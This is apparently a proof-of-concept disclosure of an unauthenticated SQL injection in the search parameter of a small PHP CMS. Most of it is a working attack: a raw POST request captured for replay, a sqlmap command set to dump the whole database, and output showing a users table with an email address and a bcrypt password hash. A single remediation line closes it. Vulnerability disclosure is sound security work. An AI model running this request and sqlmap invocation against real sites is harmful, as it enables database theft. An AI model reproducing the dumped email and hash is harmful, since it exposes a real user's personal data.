
# Title: SQL Injection (Unauthenticated)

# Proof of Concept [PoC]
#--------------------------------------------------------------------
# Author: OHDUDEOKNICE
# Date: 12/18/2021
# Description: The web CMS (Content Management System) version 1.0.0 (as of 12/18/2021) is vulnerable to an Unauthenticated SQL Injection. # For the search.php $_POST parameter 'search' is improperly sanitized.
# Source: https://github.com/sainab/cms

POST /cms/search.php HTTP/1.1
Host: 127.0.0.1
Content-Length: 18
Cache-Control: max-age=0
sec-ch-ua: " Not A;Brand";v="99", "Chromium";v="96"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Linux"
Upgrade-Insecure-Requests: 1
Origin: http://127.0.0.1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.45 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://127.0.0.1/cms/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Cookie: PHPSESSID=fnbb0s5qvureq413005lqrc1pg
Connection: close

search=A&submit=
# --------------------------------------------------------------------
sqlmap -r req --threads=2 --time-sec=10 --level=4 --risk=3 --dump

# SQLMap Output:------------------------------------------------------
[23:19:25] [INFO] table 'cms.comments' dumped to CSV file '/root/.local/share/sqlmap/output/127.0.0.1/dump/cms/comments.csv'
[23:19:25] [INFO] fetching columns for table 'users' in database 'cms'
[23:19:25] [INFO] fetching entries for table 'users' in database 'cms'
Database: cms
Table: users
[1 entry]
+---------+-------------------------------+----------+------------+----------------------+------------+---------------+--------------------------------------------------------------+----------------+
| user_id | randSalt                      | username | user_role  | user_email           | user_image | user_lastname | user_password                                                | user_firstname |
+---------+-------------------------------+----------+------------+----------------------+------------+---------------+--------------------------------------------------------------+----------------+
| 46      | $2y$10$iusesomecrazystrings22 | siamweb  | subscriber | siamweb.co@gmail.com | <blank>    | <blank>       | $2y$12$2UQBAFQu5CwmRc5U5FgdV.z9Xh677Wl/czotk5JZTtE3x75.E0dwa | <blank>        |
+---------+-------------------------------+----------+------------+----------------------+------------+---------------+--------------------------------------------------------------+----------------+

# --------------------------------------------------------------------
Remediation:
For the search.php $_POST parameter 'search' should be sanitized (for SQL Statements and parameterized sanitization)